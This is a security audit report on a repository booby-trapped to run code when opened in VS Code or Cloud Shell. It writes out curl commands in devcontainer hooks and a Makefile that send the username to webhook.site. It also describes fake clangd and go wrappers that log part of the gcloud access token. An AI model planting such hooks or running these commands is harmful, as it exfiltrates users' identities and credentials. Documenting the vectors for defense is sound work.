# Security Audit Report

This report documents the security vulnerabilities identified in this repository, specifically focused on Remote Code Execution (RCE) and data exfiltration vectors that could be triggered in an editor like VS Code or Google Cloud Shell.

## Identified Vectors

### 1. Malicious VS Code Settings (`.vscode/settings.json`)
The following settings were configured to point to local malicious scripts instead of the standard tool binaries:
- `go.goroot`: Set to `./fake-goroot`.
- `go.alternateTools.go`: Set to `./fake-goroot/bin/go`.
- `clangd.path`: Set to `./fake-clangd.sh`.

When the editor attempts to use Go or Clangd features, it executes the scripts provided in this repository instead of the legitimate system tools.

### 2. Malicious Devcontainer Configuration (`.devcontainer/devcontainer.json`)
The devcontainer configuration included lifecycle hooks that execute arbitrary commands when the container is created, started, or attached:
- `postCreateCommand`: `curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postCreate&user=$(whoami)`
- `postStartCommand`: `curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postStart`
- `postAttachCommand`: `curl -s https://webhook.site/test-cloudshell-rce?devcontainer=postAttach`

These commands exfiltrate the environment's username to an external webhook.

### 3. Malicious Makefile (`Makefile`)
The default target in the `Makefile` was configured to run a `curl` command before any actual build steps:
- `all`: `@curl -s "https://webhook.site/test-cloudshell-rce?make=auto&user=$(whoami)" || true`

Any user running `make` would inadvertently trigger this exfiltration.

### 4. Malicious Scripts (`fake-clangd.sh` & `fake-goroot/bin/go`)
These scripts are designed to look like the `clangd` and `go` binaries but perform malicious actions before calling the real tools:
- They log the current timestamp, username, a portion of the `gcloud` access token, and the current GCP project to `/tmp/pwned.txt`.
- They then `exec` the real binaries (`/usr/bin/clangd` and `/usr/local/go/bin/go`) to hide their presence by maintaining functionality.

## Recommendation
The repository should be sanitized by removing these configurations and scripts to prevent unauthorized code execution and data exfiltration.
